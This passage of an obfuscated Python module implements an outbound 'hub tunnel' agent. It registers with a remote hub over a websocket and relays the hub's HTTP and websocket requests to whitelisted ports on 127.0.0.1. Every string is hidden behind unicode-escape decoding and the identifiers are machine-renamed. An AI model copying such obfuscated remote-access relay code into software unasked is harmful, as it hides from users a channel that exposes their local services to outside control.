        if O0_var_1684 in _HUB_HOP_HEADERS or O0_var_1684.startswith(codecs.decode('\\u0078\\u002d\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0068\\u0075\\u0062\\u002d', 'unicode_escape')) or O0_var_1684.startswith(codecs.decode('\\u0078\\u002d\\u0066\\u006f\\u0072\\u0077\\u0061\\u0072\\u0064\\u0065\\u0064\\u002d', 'unicode_escape')):
            continue
        O0_var_1681[O0_var_1684] = O0_var_1683
    return O0_var_1681

class HubRegisterError(Exception):
    codecs.decode('\\u0068\\u0075\\u0062\\u0020\\u6ce8\\u518c\\u88ab\\u62d2\\u0020\\u0028\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u006e\\u0061\\u006d\\u0065\\u0020\\u002f\\u0020\\u006e\\u0061\\u006d\\u0065\\u005f\\u0074\\u0061\\u006b\\u0065\\u006e\\u0020\\u002f\\u0020\\u0066\\u0075\\u006c\\u006c\\u0020\\u002f\\u0020\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e\\u0029', 'unicode_escape')

    def __init__(self, code, message):
        super().__init__(codecs.decode('\\u005b\\u0025\\u0073\\u005d\\u0020\\u0025\\u0073', 'unicode_escape') % (code, message))
        self.code = code
        self.message = message

class LoopbackRelayError(Exception):
    codecs.decode('\\u56de\\u73af\\u8f6c\\u53d1\\u5931\\u8d25\\u0020\\u0028\\u0030\\u002e\\u0036\\u002e\\u0037\\u003a\\u0020\\u0068\\u0075\\u0062\\u0020\\u0072\\u0065\\u0071\\u0020\\u5e27\\u4e0e\\u672c\\u5730\\u0020\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u0020\\u8def\\u7531\\u5171\\u7528\\u6838\\u5fc3\\u002c\\u0020\\u0064\\u006f\\u0063\\u0073\\u002f\\u0041\\u0050\\u0049\\u002e\\u004d\\u0044\\u0020\\u0031\\u0031\\u002e\\u0032\\u0029\\u000a\\u000a\\u0020\\u0020\\u0020\\u0020\\u0063\\u006f\\u0064\\u0065\\u0020\\u679a\\u4e3e\\u0020\\u0028\\u4e0e\\u0020\\u0068\\u0075\\u0062\\u0020\\u7aef\\u0020\\u0072\\u0065\\u006c\\u0061\\u0079\\u002e\\u0067\\u006f\\u0020\\u9519\\u8bef\\u6620\\u5c04\\u5bf9\\u9f50\\u0029\\u003a\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u0070\\u006f\\u0072\\u0074\\u005f\\u006e\\u006f\\u0074\\u005f\\u0061\\u006c\\u006c\\u006f\\u0077\\u0065\\u0064\\u003a\\u0020\\u004b\\u0048\\u0055\\u0042\\u005f\\u0050\\u004f\\u0052\\u0054\\u0053\\u0020\\u672a\\u653e\\u884c\\u0020\\u0028\\u62d2\\u7edd\\u65f6\\u4e0d\\u53d1\\u8d77\\u8fde\\u63a5\\u002c\\u0020\\u65e0\\u7aef\\u53e3\\u626b\\u63cf\\u4fa7\\u4fe1\\u9053\\u0029\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u0062\\u006f\\u0064\\u0079\\u005f\\u0074\\u006f\\u006f\\u005f\\u006c\\u0061\\u0072\\u0067\\u0065\\u003a\\u0020\\u0020\\u0020\\u8bf7\\u6c42\\u002f\\u54cd\\u5e94\\u4f53\\u8d85\\u8fc7\\u0020\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0048\\u0055\\u0042\\u005f\\u004d\\u0041\\u0058\\u005f\\u0042\\u004f\\u0044\\u0059\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u006c\\u006f\\u006f\\u0070\\u0062\\u0061\\u0063\\u006b\\u005f\\u0075\\u006e\\u0072\\u0065\\u0061\\u0063\\u0068\\u0061\\u0062\\u006c\\u0065\\u003a\\u0020\\u56de\\u73af\\u8fde\\u63a5\\u5931\\u8d25\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')

    def __init__(self, code, message):
        super().__init__(codecs.decode('\\u005b\\u0025\\u0073\\u005d\\u0020\\u0025\\u0073', 'unicode_escape') % (code, message))
        self.code = code
        self.message = message

def _loopback_relay_prepare(port, whitelist, method, path, query, headers, body, max_body, forwarded_for=None):
    if whitelist is not None and port not in whitelist:
        raise LoopbackRelayError(codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u005f\\u006e\\u006f\\u0074\\u005f\\u0061\\u006c\\u006c\\u006f\\u0077\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u7aef\\u53e3\\u0020\\u0025\\u0064\\u0020\\u672a\\u5728\\u53cd\\u4ee3\\u767d\\u540d\\u5355', 'unicode_escape') % port)
    if body is not None and len(body) > max_body:
        raise LoopbackRelayError(codecs.decode('\\u0062\\u006f\\u0064\\u0079\\u005f\\u0074\\u006f\\u006f\\u005f\\u006c\\u0061\\u0072\\u0067\\u0065', 'unicode_escape'), codecs.decode('\\u8bf7\\u6c42\\u4f53\\u8d85\\u8fc7\\u0020\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0048\\u0055\\u0042\\u005f\\u004d\\u0041\\u0058\\u005f\\u0042\\u004f\\u0044\\u0059\\u0020\\u0028\\u0025\\u0064\\u0020\\u5b57\\u8282\\u0029', 'unicode_escape') % max_body)
    O0_var_1685 = codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u003a\\u002f\\u002f\\u0031\\u0032\\u0037\\u002e\\u0030\\u002e\\u0030\\u002e\\u0031\\u003a\\u0025\\u0064\\u0025\\u0073', 'unicode_escape') % (port, path)
    if query:
        O0_var_1685 += codecs.decode('\\u003f', 'unicode_escape') + query
    O0_var_1686 = O0_fn_51(headers)
    if forwarded_for:
        O0_var_1686[codecs.decode('\\u0078\\u002d\\u0066\\u006f\\u0072\\u0077\\u0061\\u0072\\u0064\\u0065\\u0064\\u002d\\u0066\\u006f\\u0072', 'unicode_escape')] = forwarded_for
    return (O0_var_1685, O0_var_1686)

async def O0_fn_52(O0_var_1687, *, port, whitelist, method, path, query, headers, body, relay_timeout, max_body, forwarded_for=None):
    O0_var_1688, O0_var_1689 = _loopback_relay_prepare(port, whitelist, method, path, query, headers, body, max_body, forwarded_for)
    try:
        O0_var_1690 = await O0_var_1687.request(method, O0_var_1688, data=body if body else None, headers=O0_var_1689, timeout=aiohttp.ClientTimeout(total=None, connect=10, sock_connect=10, sock_read=relay_timeout))
        return (O0_var_1690.status, dict(O0_var_1690.headers), O0_var_1690)
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        raise LoopbackRelayError(codecs.decode('\\u006c\\u006f\\u006f\\u0070\\u0062\\u0061\\u0063\\u006b\\u005f\\u0075\\u006e\\u0072\\u0065\\u0061\\u0063\\u0068\\u0061\\u0062\\u006c\\u0065', 'unicode_escape'), str(exc)[:300])

async def O0_fn_53(O0_var_1691, *, port, whitelist, method, path, query, headers, body, relay_timeout, max_body, request_fn=None, forwarded_for=None):
    O0_var_1692, O0_var_1693 = _loopback_relay_prepare(port, whitelist, method, path, query, headers, body, max_body, forwarded_for)
    try:
        if request_fn is not None:
            O0_var_1694, O0_var_1695, O0_var_1696 = await request_fn(O0_var_1691, method, O0_var_1692, O0_var_1693, body)
        else:
            async with O0_var_1691.request(method, O0_var_1692, data=body if body else None, headers=O0_var_1693, timeout=aiohttp.ClientTimeout(total=relay_timeout)) as O0_var_1697:
                O0_var_1694 = O0_var_1697.status
                O0_var_1695 = dict(O0_var_1697.headers)
                O0_var_1696 = await O0_var_1697.read()
    except asyncio.CancelledError:
        raise
    except LoopbackRelayError:
        raise
    except Exception as exc:
        raise LoopbackRelayError(codecs.decode('\\u006c\\u006f\\u006f\\u0070\\u0062\\u0061\\u0063\\u006b\\u005f\\u0075\\u006e\\u0072\\u0065\\u0061\\u0063\\u0068\\u0061\\u0062\\u006c\\u0065', 'unicode_escape'), str(exc)[:300])
    if len(O0_var_1696) > max_body:
        raise LoopbackRelayError(codecs.decode('\\u0062\\u006f\\u0064\\u0079\\u005f\\u0074\\u006f\\u006f\\u005f\\u006c\\u0061\\u0072\\u0067\\u0065', 'unicode_escape'), codecs.decode('\\u54cd\\u5e94\\u4f53\\u8d85\\u8fc7\\u0020\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0048\\u0055\\u0042\\u005f\\u004d\\u0041\\u0058\\u005f\\u0042\\u004f\\u0044\\u0059\\u0020\\u0028\\u0025\\u0064\\u0020\\u5b57\\u8282\\u0029', 'unicode_escape') % max_body)
    return (O0_var_1694, O0_var_1695, O0_var_1696)

class HubTunnelManager:
    codecs.decode('\\u004b\\u004d\\u004f\\u0044\\u0045\\u003d\\u0033\\u0020\\u51fa\\u7ad9\\u96a7\\u9053\\u7ba1\\u7406\\u5668\\u0020\\u0028\\u7ed3\\u6784\\u955c\\u50cf\\u0020\\u0041\\u0072\\u0067\\u006f\\u0054\\u0075\\u006e\\u006e\\u0065\\u006c\\u004d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072\\u0020\\u002f\\u0020\\u0030\\u002e\\u0036\\u002e\\u0034\\u0020\\u72b6\\u6001\\u60ef\\u4f8b\\u0029\\u000a\\u000a\\u0020\\u0020\\u0020\\u0020\\u6d4b\\u8bd5\\u6ce8\\u5165\\u7f1d\\u0020\\u0028\\u751f\\u4ea7\\u6052\\u0020\\u004e\\u006f\\u006e\\u0065\\u002c\\u0020\\u53c2\\u7167\\u0020\\u0043\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u0051\\u0075\\u0069\\u0063\\u006b\\u0054\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u005f\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0065\\u0072\\u0020\\u6a21\\u5f0f\\u0029\\u003a\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u005f\\u0077\\u0073\\u005f\\u0066\\u0061\\u0063\\u0074\\u006f\\u0072\\u0079\\u0028\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e\\u002c\\u0020\\u0075\\u0072\\u006c\\u0029\\u0020\\u2192\\u0020\\u0061\\u0073\\u0079\\u006e\\u0063\\u0020\\u0063\\u006f\\u006e\\u0074\\u0065\\u0078\\u0074\\u0020\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072\\u0020\\u0028\\u751f\\u4ea7\\u0020\\u2192\\u0020\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e\\u002e\\u0077\\u0073\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0029\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u005f\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0028\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e\\u002c\\u0020\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064\\u002c\\u0020\\u0075\\u0072\\u006c\\u002c\\u0020\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073\\u002c\\u0020\\u0062\\u006f\\u0064\\u0079\\u0029\\u0020\\u2192\\u0020\\u0028\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073\\u002c\\u0020\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073\\u002c\\u0020\\u0062\\u006f\\u0064\\u0079\\u0029\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')

    def __init__(self, O0_var_1698, O0_var_1699, port, ports=None, source=codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074\\u0075\\u0070', 'unicode_escape'), group=codecs.decode('', 'unicode_escape')):
        self.hub_url = O0_fn_46(O0_var_1698)
        self.kname = (O0_var_1699 or codecs.decode('', 'unicode_escape')).strip().lower()
        self.port = int(port)
        self.ports = list(ports or [])
        self.source = source
        self.log = Logger
        O0_var_1700 = O0_fn_44(Config.KHUB_PUBLIC_URL)
        if O0_var_1700:
            self.log.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u004b\\u0048\\u0055\\u0042\\u005f\\u0050\\u0055\\u0042\\u004c\\u0049\\u0043\\u005f\\u0055\\u0052\\u004c\\u0020', 'unicode_escape') + str(O0_var_1700) + codecs.decode('\\u002c\\u0020\\u56de\\u9000\\u672c\\u8f6e\\u5b9e\\u9645\\u0020\\u0048\\u0075\\u0062\\u0020\\u57fa\\u5740\\u4e0a\\u62a5', 'unicode_escape'))
            self.public_url = None
        else:
            self.public_url = (Config.KHUB_PUBLIC_URL or codecs.decode('', 'unicode_escape')).strip().rstrip(codecs.decode('\\u002f', 'unicode_escape')) or None
        O0_var_1701 = O0_fn_45(group)
        if O0_var_1701:
            self.log.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u26a0\\ufe0f\\u0020', 'unicode_escape') + str(O0_var_1701) + codecs.decode('\\u0020\\u0028\\u6e90\\u503c\\u0020', 'unicode_escape') + repr(group) + codecs.decode('\\u0029\\u002c\\u0020\\u56de\\u9000\\u6839\\u7ec4\\u4e0a\\u62a5', 'unicode_escape'))
            self.group = codecs.decode('', 'unicode_escape')
        else:
            self.group = (group or codecs.decode('', 'unicode_escape')).strip().lower()
        self.resolved_hub = None if O0_fn_1(self.hub_url) else self.hub_url
        self.relay_url = codecs.decode('\\u0025\\u0073\\u002f\\u0025\\u0073', 'unicode_escape') % (self.public_url or self.resolved_hub or self.hub_url, self.kname)
        self.status = codecs.decode('\\u0072\\u0065\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006e\\u0067', 'unicode_escape')
        self.last_error = None
        self.last_error_at = None
        self.consecutive_failures = 0
        self.last_connected_at = None
        self.relay_count = 0
        self._register_error = None
        self._count_lock = threading.Lock()
        self._ping_interval = max(5.0, float(Config.KISAMA_HUB_PING_INTERVAL))
        self._retry_base = max(0.5, float(Config.KISAMA_HUB_RETRY_BASE_SECONDS))
        self._retry_max = max(self._retry_base, float(Config.KISAMA_HUB_RETRY_MAX_SECONDS))
        self._relay_timeout = max(5.0, float(Config.KISAMA_HUB_RELAY_TIMEOUT))
        self._max_body = max(1, int(Config.KISAMA_HUB_MAX_BODY))
        self._ws_factory = None
        self._request = None
        self._stop = threading.Event()
        self._thread = None
        self._loop = None
        self._main_task = None
        self._ws_lock = asyncio.Lock()

    def snapshot(self):
        with self._count_lock:
            O0_var_1702 = self.relay_count
        return {codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): self.status, codecs.decode('\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065', 'unicode_escape'): self.source, codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): self.hub_url, codecs.decode('\\u0072\\u0065\\u0073\\u006f\\u006c\\u0076\\u0065\\u0064\\u005f\\u0068\\u0075\\u0062', 'unicode_escape'): self.resolved_hub, codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): self.kname, codecs.decode('\\u0075\\u0072\\u006c', 'unicode_escape'): self.relay_url, codecs.decode('\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u0075\\u0072\\u006c', 'unicode_escape'): self.public_url or self.resolved_hub or self.hub_url, codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape'): self.group, codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): sorted(self.ports), codecs.decode('\\u0063\\u006f\\u006e\\u0073\\u0065\\u0063\\u0075\\u0074\\u0069\\u0076\\u0065\\u005f\\u0066\\u0061\\u0069\\u006c\\u0075\\u0072\\u0065\\u0073', 'unicode_escape'): self.consecutive_failures, codecs.decode('\\u006c\\u0061\\u0073\\u0074\\u005f\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): self.last_error, codecs.decode('\\u006c\\u0061\\u0073\\u0074\\u005f\\u0065\\u0072\\u0072\\u006f\\u0072\\u005f\\u0061\\u0074', 'unicode_escape'): self.last_error_at, codecs.decode('\\u006c\\u0061\\u0073\\u0074\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape'): self.last_connected_at, codecs.decode('\\u0072\\u0065\\u006c\\u0061\\u0079\\u005f\\u0063\\u006f\\u0075\\u006e\\u0074', 'unicode_escape'): O0_var_1702}

    def wait_connected(self, timeout=15.0):
        O0_var_1703 = time.time() + max(1.0, float(timeout))
        while time.time() < O0_var_1703:
            if self._stop.is_set():
                return (False, ConnectionError(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0073\\u0074\\u006f\\u0070\\u0070\\u0065\\u0064', 'unicode_escape')))
            if self._register_error is not None:
                return (False, self._register_error)
            if self.status == codecs.decode('\\u0061\\u006c\\u0069\\u0076\\u0065', 'unicode_escape'):
                return (True, None)
            time.sleep(0.2)
        return (False, TimeoutError(codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072\\u0020\\u006e\\u006f\\u0074\\u0020\\u0063\\u006f\\u006e\\u0066\\u0069\\u0072\\u006d\\u0065\\u0064\\u0020\\u0069\\u006e\\u0020\\u0025\\u002e\\u0030\\u0066\\u0073', 'unicode_escape') % float(timeout)))

    def _record_failure(self, message):
        self.consecutive_failures += 1
        self.status = codecs.decode('\\u0072\\u0065\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006e\\u0067', 'unicode_escape')
        self.last_error = str(message)[:300]
        self.last_error_at = datetime.now(timezone.utc).isoformat().replace(codecs.decode('\\u002b\\u0030\\u0030\\u003a\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u005a', 'unicode_escape'))

    def _backoff(self):
        return min(self._retry_base * 2 ** max(0, self.consecutive_failures - 1), self._retry_max)

    def start(self):
        if self._thread is not None and self._thread.is_alive():
            return
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, daemon=True, name=codecs.decode('\\u0068\\u0075\\u0062\\u002d\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002d\\u0025\\u0073', 'unicode_escape') % self.kname)
        self._thread.start()

    def stop(self):
        self._stop.set()
        O0_var_1704, O0_var_1705 = (self._loop, self._main_task)
        if O0_var_1704 is not None and O0_var_1705 is not None and O0_var_1704.is_running():
            try:
                O0_var_1704.call_soon_threadsafe(O0_var_1705.cancel)
            except RuntimeError:
                pass
        if self._thread is not None:
            self._thread.join(timeout=3.0)

    def _run(self):
        O0_var_1706 = asyncio.new_event_loop()
        asyncio.set_event_loop(O0_var_1706)
        self._loop = O0_var_1706

        async def _entry():
            self._main_task = asyncio.current_task()
            await self._run_loop()
        try:
            O0_var_1706.run_until_complete(_entry())
        except asyncio.CancelledError:
            pass
        except Exception as exc:
            self._record_failure(exc)
            self.status = codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')
        finally:
            try:
                O0_var_1706.run_until_complete(O0_var_1706.shutdown_asyncgens())
            except Exception:
                pass
            O0_var_1706.close()
            self._loop = None
            self._main_task = None

    async def _run_loop(self):
        O0_var_1707 = aiohttp.TCPConnector(limit=16)
        async with aiohttp.ClientSession(connector=O0_var_1707, auto_decompress=False, timeout=aiohttp.ClientTimeout(total=None)) as O0_var_1708:
            while not self._stop.is_set():
                try:
                    await self._connect_once(O0_var_1708)
                except asyncio.CancelledError:
                    raise
                except Exception as exc:
                    self._record_failure(exc)
                    if isinstance(exc, HubRegisterError):
                        self._register_error = exc
                    else:
                        self._register_error = None
                if self._stop.is_set():
                    break
                O0_var_1709 = self._backoff()
                self.log.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u96a7\\u9053\\u65ad\\u5f00\\u0020\\u0028', 'unicode_escape') + str(self.last_error) + codecs.decode('\\u0029\\u002c\\u0020', 'unicode_escape') + format(O0_var_1709, codecs.decode('\\u002e\\u0031\\u0066', 'unicode_escape')) + codecs.decode('\\u0073\\u0020\\u540e\\u7b2c\\u0020', 'unicode_escape') + str(self.consecutive_failures) + codecs.decode('\\u0020\\u6b21\\u91cd\\u8fde', 'unicode_escape'))
                await self._interruptible_sleep(O0_var_1709)

    async def _interruptible_sleep(self, O0_var_1710):
        O0_var_1711 = time.time() + O0_var_1710
        while not self._stop.is_set() and time.time() < O0_var_1711:
            await asyncio.sleep(min(0.25, max(0.0, O0_var_1711 - time.time())))

    async def _connect_once(self, O0_var_1712):
        O0_var_1713 = O0_fn_47(self.hub_url)
        if O0_var_1713:
            raise ConnectionError(O0_var_1713)
        O0_var_1714 = self.hub_url
        if O0_fn_1(self.hub_url):
            O0_var_1714 = await O0_fn_49(O0_var_1712, self.hub_url, self._request)
        self.resolved_hub = O0_var_1714
        self.relay_url = codecs.decode('\\u0025\\u0073\\u002f\\u0025\\u0073', 'unicode_escape') % (self.public_url or O0_var_1714, self.kname)
        O0_var_1715 = self._ws_factory or (lambda s, url: s.ws_connect(url, autoping=True, timeout=None))
        async with O0_var_1715(O0_var_1712, O0_fn_50(O0_var_1714)) as O0_var_1716:
            O0_var_1717 = {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0076', 'unicode_escape'): 1, codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): self.kname, codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): Config.AGENT_VERSION, codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): sorted(self.ports)}
            O0_var_1717[codecs.decode('\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u0075\\u0072\\u006c', 'unicode_escape')] = self.public_url or O0_var_1714
            if self.group:
                O0_var_1717[codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape')] = self.group
            await self._send(O0_var_1716, O0_var_1717)
            O0_var_1718 = await O0_var_1716.receive(timeout=15)
            if O0_var_1718.type != aiohttp.WSMsgType.TEXT:
                raise ConnectionError(codecs.decode('\\u0068\\u0075\\u0062\\u0020\\u6ce8\\u518c\\u5e94\\u7b54\\u5f02\\u5e38\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % O0_var_1718.type)
            O0_var_1719 = json.loads(O0_var_1718.data)
            if not O0_var_1719.get(codecs.decode('\\u006f\\u006b', 'unicode_escape')):
                raise HubRegisterError(O0_var_1719.get(codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'), codecs.decode('\\u0075\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape')), O0_var_1719.get(codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')))
            self.status = codecs.decode('\\u0061\\u006c\\u0069\\u0076\\u0065', 'unicode_escape')
            self.consecutive_failures = 0
            self.last_error = None
            self.last_connected_at = datetime.now(timezone.utc).isoformat().replace(codecs.decode('\\u002b\\u0030\\u0030\\u003a\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u005a', 'unicode_escape'))
            self.log.info(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u2705\\u0020\\u5df2\\u8fde\\u63a5\\u0020\\u0068\\u0075\\u0062\\u0020', 'unicode_escape') + str(self.resolved_hub) + codecs.decode('\\u0020\\u0028\\u6ce8\\u518c\\u540d\\u0020', 'unicode_escape') + str(self.kname) + codecs.decode('\\u002c\\u0020\\u4e2d\\u7ee7\\u5730\\u5740\\u0020', 'unicode_escape') + str(self.relay_url) + codecs.decode('\\u0029', 'unicode_escape'))
            await self._pump(O0_var_1712, O0_var_1716)

    async def _send(self, O0_var_1720, O0_var_1721):
        async with self._ws_lock:
            await O0_var_1720.send_json(O0_var_1721)

    async def _pump(self, O0_var_1722, O0_var_1723):
        O0_var_1724 = {}
        O0_var_1725 = {}
        O0_var_1726 = asyncio.create_task(self._ping_loop(O0_var_1723))
        try:
            while not self._stop.is_set():
                O0_var_1727 = await O0_var_1723.receive()
                if O0_var_1727.type == aiohttp.WSMsgType.TEXT:
                    try:
                        O0_var_1728 = json.loads(O0_var_1727.data)
                    except ValueError:
                        continue
                    O0_var_1729 = O0_var_1728.get(codecs.decode('\\u0074', 'unicode_escape'))
                    if O0_var_1729 == codecs.decode('\\u0070\\u006f\\u006e\\u0067', 'unicode_escape'):
                        continue
                    if O0_var_1729 == codecs.decode('\\u0072\\u0065\\u0071', 'unicode_escape'):
                        O0_var_1730 = int(O0_var_1728.get(codecs.decode('\\u0069\\u0064', 'unicode_escape')) or 0)
                        O0_var_1731 = asyncio.create_task(self._handle_req(O0_var_1722, O0_var_1723, O0_var_1728))
                        O0_var_1724[O0_var_1730] = O0_var_1731
                        O0_var_1731.add_done_callback(lambda _t, _rid=O0_var_1730: O0_var_1724.pop(_rid, None))
                    elif O0_var_1729 == codecs.decode('\\u0077\\u0073\\u005f\\u006f\\u0070\\u0065\\u006e', 'unicode_escape'):
                        O0_var_1732 = int(O0_var_1728.get(codecs.decode('\\u0069\\u0064', 'unicode_escape')) or 0)
                        O0_var_1733 = HubWSStream(self, O0_var_1722, O0_var_1723, O0_var_1732, O0_var_1728)
                        O0_var_1725[O0_var_1732] = O0_var_1733
                        O0_var_1733.start()
                    elif O0_var_1729 == codecs.decode('\\u0077\\u0073\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'):
                        O0_var_1733 = O0_var_1725.get(int(O0_var_1728.get(codecs.decode('\\u0069\\u0064', 'unicode_escape')) or 0))
                        if O0_var_1733 is not None:
                            O0_var_1733.from_hub(O0_var_1728)
                    elif O0_var_1729 == codecs.decode('\\u0077\\u0073\\u005f\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape'):
                        O0_var_1733 = O0_var_1725.pop(int(O0_var_1728.get(codecs.decode('\\u0069\\u0064', 'unicode_escape')) or 0), None)
                        if O0_var_1733 is not None:
                            O0_var_1733.close_from_hub(O0_var_1728)
                elif O0_var_1727.type in (aiohttp.WSMsgType.CLOSE, aiohttp.WSMsgType.CLOSING, aiohttp.WSMsgType.CLOSED, aiohttp.WSMsgType.ERROR):
                    raise ConnectionError(codecs.decode('\\u0068\\u0075\\u0062\\u0020\\u8fde\\u63a5\\u5173\\u95ed\\u002f\\u9519\\u8bef\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % O0_var_1727.type.name)
        finally:
            O0_var_1726.cancel()
            for O0_var_1731 in O0_var_1724.values():
                O0_var_1731.cancel()
            for O0_var_1733 in O0_var_1725.values():
                O0_var_1733.stop()

    async def _ping_loop(self, O0_var_1734):
        try:
            while True:
                await asyncio.sleep(self._ping_interval)
                if self._stop.is_set():
                    return
                await self._send(O0_var_1734, {codecs.decode('\\u0074', 'unicode_escape'): codecs.decode('\\u0070\\u0069\\u006e\\u0067', 'unicode_escape')})
        except asyncio.CancelledError:
            raise
        except Exception:
            return

    async def _handle_req(self, O0_var_1735, O0_var_1736, O0_var_1737):
        O0_var_1738 = int(O0_var_1737.get(codecs.decode('\\u0069\\u0064', 'unicode_escape')) or 0)
        O0_var_1739 = O0_var_1737.get(codecs.decode('\\u006d\\u006f\\u0064\\u0065', 'unicode_escape')) or codecs.decode('\\u0061\\u0070\\u0069', 'unicode_escape')
        O0_var_1740 = str(O0_var_1737.get(codecs.decode('\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape')) or codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape')).upper()
        O0_var_1741 = O0_var_1737.get(codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')) or codecs.decode('\\u002f', 'unicode_escape')
        O0_var_1742 = O0_var_1737.get(codecs.decode('\\u0071\\u0075\\u0065\\u0072\\u0079', 'unicode_escape')) or codecs.decode('', 'unicode_escape')
        O0_var_1743 = base64.b64decode(O0_var_1737.get(codecs.decode('\\u0062\\u006f\\u0064\\u0079\\u005f\\u0062\\u0036\\u0034', 'unicode_escape')) or codecs.decode('', 'unicode_escape')) if O0_var_1737.get(codecs.decode('\\u0062\\u006f\\u0064\\u0079\\u005f\\u0062\\u0036\\u0034', 'unicode_escape')) else b''
        with self._count_lock:
            self.relay_count += 1
        try:
            if O0_var_1739 == codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'):
                O0_var_1744 = int(O0_var_1737.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')) or 0)
                O0_var_1745 = O0_fn_66(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'))
            else:
                O0_var_1744 = self.port
                O0_var_1745 = None
            O0_var_1746, O0_var_1747, O0_var_1748 = await O0_fn_53(O0_var_1735, port=O0_var_1744, whitelist=O0_var_1745, method=O0_var_1740, path=O0_var_1741, query=O0_var_1742, headers=O0_var_1737.get(codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')), body=O0_var_1743, relay_timeout=self._relay_timeout, max_body=self._max_body, request_fn=self._request)
